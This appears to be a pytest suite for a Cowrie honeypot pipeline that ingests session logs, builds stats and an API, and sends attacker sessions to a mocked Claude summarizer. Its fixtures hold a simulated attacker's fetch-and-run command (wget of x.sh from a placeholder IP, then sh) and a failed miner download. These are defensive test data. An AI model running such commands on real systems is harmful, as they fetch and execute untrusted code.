"""End-to-end tests of the processing pipeline against moto: agent batch -> ingest -> summarizer -> api."""

import gzip
import json
from datetime import datetime, timedelta, timezone
from types import SimpleNamespace

import boto3
import pytest

import api
import common
import ingest
import summarizer

NOW = datetime.now(timezone.utc).replace(microsecond=0)


def ts(seconds):
    return (NOW + timedelta(seconds=seconds)).strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def cowrie(eventid, session, seconds, **fields):
    return {"eventid": eventid, "session": session, "src_ip": "185.220.101.1", "sensor": "srv-web01",
            "timestamp": ts(seconds), "message": "", **fields}


def header(events=0, **extra):
    return {"eventid": "botpot.batch", "region": "us-east-1", "sensor_id": "i-0abc", "public_ip": "198.51.100.7",
            "sent_at": common.iso(common.now()), "events": events, "cowrie_running": True, **extra}


ATTACK = [
    cowrie("cowrie.session.connect", "aaa111", 0, src_port=50000, dst_ip="172.17.0.2", dst_port=2222, protocol="ssh"),
    cowrie("cowrie.client.version", "aaa111", 1, version="SSH-2.0-Go"),
    cowrie("cowrie.client.kex", "aaa111", 1, hassh="x"),
    cowrie("cowrie.login.failed", "aaa111", 2, username="root", password="root"),
    cowrie("cowrie.login.failed", "aaa111", 3, username="admin", password=""),
    cowrie("cowrie.login.success", "aaa111", 4, username="root", password="admin123"),
    cowrie("cowrie.command.input", "aaa111", 5, input="uname -a"),
    cowrie("cowrie.command.input", "aaa111", 6, input="cd /tmp; wget http://203.0.113.9/x.sh; sh x.sh"),
    cowrie("cowrie.session.file_download", "aaa111", 7, url="http://203.0.113.9/x.sh", shasum="ab" * 32,
           outfile="var/lib/cowrie/downloads/" + "ab" * 32),
    cowrie("cowrie.session.closed", "aaa111", 9, duration_ms=9200),  # Cowrie 3.x format
]
SCANNER = [  # a brute-force session with no commands, never summarized
    cowrie("cowrie.session.connect", "bbb222", 0, src_port=40000, dst_port=2223, protocol="telnet"),
    cowrie("cowrie.login.failed", "bbb222", 1, username="root", password="root"),
    cowrie("cowrie.session.closed", "bbb222", 2, duration=2.0),
]


@pytest.fixture
def pipeline(aws, monkeypatch):
    invoked = []
    monkeypatch.setattr(ingest, "s3", boto3.client("s3", region_name="us-east-1"))
    monkeypatch.setattr(ingest, "lambda_client", SimpleNamespace(invoke=lambda **kw: invoked.append(json.loads(kw["Payload"]))))
    monkeypatch.setattr(ingest.geoip, "lookup", lambda ip: {"country": "Germany", "country_code": "DE", "city": "Berlin",
                                                           "lat": 52.52, "lon": 13.405} if ip else {})
    return SimpleNamespace(table=aws, invoked=invoked)


def put_batch(key, events):
    body = gzip.compress(("\n".join(json.dumps(e) for e in events) + "\n").encode())
    boto3.client("s3", region_name="us-east-1").put_object(Bucket="botpot-test-logs", Key=key, Body=body)
    return {"Records": [{"s3": {"bucket": {"name": "botpot-test-logs"}, "object": {"key": key}}}]}


def call_api(route, path=None, query=None):
    resp = api.lambda_handler({"routeKey": route, "pathParameters": path, "queryStringParameters": query}, None)
    return resp["statusCode"], json.loads(resp["body"])


def test_batch_builds_sessions_transcripts_stats_and_heartbeat(pipeline):
    ingest.handler(put_batch("raw/us-east-1/i-0abc/2026/12/06/1.jsonl.gz", [header(13)] + ATTACK + SCANNER), None)

    status, s = call_api("GET /v1/sessions/{id}", {"id": "aaa111"})
    assert status == 200
    assert s["src_ip"] == "185.220.101.1" and s["country"] == "Germany" and s["city"] == "Berlin"
    assert s["protocol"] == "ssh" and s["sensor_region"] == "us-east-1" and s["client_version"] == "SSH-2.0-Go"
    assert s["login_attempts"] == 3 and s["login_success"] is True and s["password"] == "admin123"
    assert s["command_count"] == 2 and s["closed"] is True and s["duration"] == 9.2
    assert s["downloads"][0]["url"] == "http://203.0.113.9/x.sh"
    assert s["summary_status"] == "pending"
    kinds = [e["kind"] for e in s["events"]]
    assert kinds == ["connect", "client_version", "login_failed", "login_failed", "login_success",
                     "command", "command", "download", "closed"]  # kex is archived in S3 only
    assert pipeline.invoked == [{"session_id": "aaa111"}]  # only the session that ran commands

    status, feed = call_api("GET /v1/sessions")
    assert status == 200 and {x["session_id"] for x in feed["sessions"]} == {"aaa111", "bbb222"}

    _, pw = call_api("GET /v1/stats/{name}", {"name": "passwords"})
    assert {"value": "root", "count": 2} in pw["top"] and {"value": "(empty)", "count": 1} in pw["top"]
    _, regions = call_api("GET /v1/stats/{name}", {"name": "regions"})
    assert regions["top"] == [{"value": "us-east-1", "count": 2}]
    _, cmds = call_api("GET /v1/stats/{name}", {"name": "commands"})
    assert cmds["total"] == 2

    status, health = call_api("GET /v1/health")
    assert status == 200 and health["sensors"][0]["healthy"] is True and "public_ip" not in health["sensors"][0]
    _, sensors = call_api("GET /v1/sensors")
    assert sensors["sensors"][0]["public_ip"] == "198.51.100.7"


def test_same_object_twice_is_counted_once(pipeline):
    event = put_batch("raw/us-east-1/i-0abc/2026/12/06/2.jsonl.gz", [header(3)] + SCANNER)
    ingest.handler(event, None)
    ingest.handler(event, None)  # S3 delivers at least once
    _, s = call_api("GET /v1/sessions/{id}", {"id": "bbb222"})
    assert s["login_attempts"] == 1
    _, users = call_api("GET /v1/stats/{name}", {"name": "usernames"})
    assert users["top"] == [{"value": "root", "count": 1}]


def test_abandoned_claim_is_retried_but_finished_one_is_not(pipeline, monkeypatch):
    key = "raw/us-east-1/i-0abc/2026/12/06/3.jsonl.gz"
    event = put_batch(key, [header(3)] + SCANNER)
    assert common.claim_object(key)  # a run that then timed out: claim left "processing"
    ingest.handler(event, None)      # retry inside the stale window: skipped
    assert call_api("GET /v1/sessions/{id}", {"id": "bbb222"})[0] == 404

    monkeypatch.setenv("CLAIM_STALE_SECONDS", "-1")  # pretend the claim is now older than the timeout
    ingest.handler(event, None)      # retry after the timeout: takes over and processes it
    _, s = call_api("GET /v1/sessions/{id}", {"id": "bbb222"})
    assert s["login_attempts"] == 1

    ingest.handler(event, None)      # finished objects are never reprocessed, however old
    _, s = call_api("GET /v1/sessions/{id}", {"id": "bbb222"})
    assert s["login_attempts"] == 1


def test_failed_download_is_in_transcript_and_prompt(pipeline):
    events = ATTACK[:8] + [cowrie("cowrie.session.file_download.failed", "aaa111", 7, url="http://example.com/miner.sh")] + ATTACK[9:]
    ingest.process_batch([header()] + events)
    _, s = call_api("GET /v1/sessions/{id}", {"id": "aaa111"})
    assert "download_failed" in [e["kind"] for e in s["events"]]
    assert "[download failed] http://example.com/miner.sh" in summarizer.render_session(s, s["events"])


def test_session_split_across_batches(pipeline):
    ingest.process_batch([header(5)] + ATTACK[:7])
    assert pipeline.invoked == []  # not closed yet
    ingest.process_batch([header(3)] + ATTACK[7:])
    _, s = call_api("GET /v1/sessions/{id}", {"id": "aaa111"})
    assert s["command_count"] == 2 and s["start_time"] == ts(0) and s["closed"] is True
    assert len(s["events"]) == 9
    assert pipeline.invoked == [{"session_id": "aaa111"}]


def test_heartbeat_only_batch_marks_sensor_alive(pipeline):
    ingest.process_batch([header(0)])
    status, health = call_api("GET /v1/health")
    assert status == 200 and health["status"] == "healthy"


def test_stale_or_missing_sensor_is_503(pipeline):
    status, _ = call_api("GET /v1/health")
    assert status == 503
    ingest.process_batch([header(0, sent_at=common.iso(common.now() - timedelta(minutes=10)))])
    status, health = call_api("GET /v1/health")
    assert status == 503 and health["sensors"][0]["healthy"] is False


def test_api_errors(pipeline):
    assert call_api("GET /v1/sessions/{id}", {"id": "nope"})[0] == 404
    assert call_api("GET /v1/stats/{name}", {"name": "nope"})[0] == 404
    assert call_api("GET /v1/sessions", query={"limit": "500"})[0] == 400
    assert call_api("GET /v1/sessions", query={"limit": "x"})[0] == 400
    assert call_api("GET /v1/sessions", query={"cursor": "%%%"})[0] == 400
    assert call_api("GET /v1/nope")[0] == 404


def test_sessions_pagination(pipeline):
    for i in range(3):
        ingest.process_batch([cowrie("cowrie.session.connect", f"s{i}", i, dst_port=2222, protocol="ssh")])
    _, page1 = call_api("GET /v1/sessions", query={"limit": "2"})
    assert [x["session_id"] for x in page1["sessions"]] == ["s2", "s1"] and page1["next_cursor"]
    _, page2 = call_api("GET /v1/sessions", query={"limit": "2", "cursor": page1["next_cursor"]})
    assert [x["session_id"] for x in page2["sessions"]] == ["s0"]


class FakeClaude:
    def __init__(self, stop_reason="end_turn", text="The attacker logged in as root and fetched a script."):
        self.calls = []
        self.reply = SimpleNamespace(stop_reason=stop_reason, model="anthropic.claude-opus-5-5",
                                     content=[SimpleNamespace(type="thinking", thinking=""),
                                              SimpleNamespace(type="text", text=text)])
        self.beta = SimpleNamespace(messages=SimpleNamespace(create=self._create))

    def _create(self, **kwargs):
        self.calls.append(kwargs)
        return self.reply


def test_summarizer_calls_claude_then_uses_cache(pipeline, monkeypatch):
    fake = FakeClaude()
    monkeypatch.setattr(summarizer, "client", lambda: fake)
    ingest.process_batch([header()] + ATTACK)
    assert summarizer.handler({"session_id": "aaa111"}, None) == {"status": "done"}
    _, s = call_api("GET /v1/sessions/{id}", {"id": "aaa111"})
    assert s["summary"].startswith("The attacker") and s["summary_status"] == "done"
    prompt = fake.calls[0]["messages"][0]["content"]
    assert "$ uname -a" in prompt and "[login ok] root / admin123" in prompt and "<session>" in prompt
    assert fake.calls[0]["output_config"] == {"effort": "low"}

    # A different session running the same commands reuses the cached summary.
    replay = [dict(e, session="ccc333") for e in ATTACK]
    ingest.process_batch([header()] + replay)
    summarizer.handler({"session_id": "ccc333"}, None)
    _, s2 = call_api("GET /v1/sessions/{id}", {"id": "ccc333"})
    assert s2["summary"] == s["summary"] and s2["summary_cached"] is True
    assert len(fake.calls) == 1


def test_summarizer_quota_and_refusal(pipeline, monkeypatch):
    ingest.process_batch([header()] + ATTACK)
    monkeypatch.setattr(summarizer, "DAILY_LIMIT", 0)
    monkeypatch.setattr(summarizer, "client", lambda: FakeClaude())
    assert summarizer.handler({"session_id": "aaa111"}, None) == {"status": "quota_exceeded"}

    monkeypatch.setattr(summarizer, "DAILY_LIMIT", 5)
    monkeypatch.setattr(summarizer, "client", lambda: FakeClaude(stop_reason="refusal", text=""))
    assert summarizer.handler({"session_id": "aaa111", "force": True}, None) == {"status": "refused"}


def test_summarizer_records_bedrock_errors(pipeline, monkeypatch):
    import anthropic
    import httpx2

    def boom(**kwargs):
        raise anthropic.APIConnectionError(request=httpx2.Request("POST", "https://bedrock-mantle.us-east-1.api.aws"))

    monkeypatch.setattr(summarizer, "client", lambda: SimpleNamespace(beta=SimpleNamespace(messages=SimpleNamespace(create=boom))))
    ingest.process_batch([header()] + ATTACK)
    assert summarizer.handler({"session_id": "aaa111"}, None) == {"status": "error"}
    _, s = call_api("GET /v1/sessions/{id}", {"id": "aaa111"})
    assert s["summary_status"] == "error" and s["summary_error"]
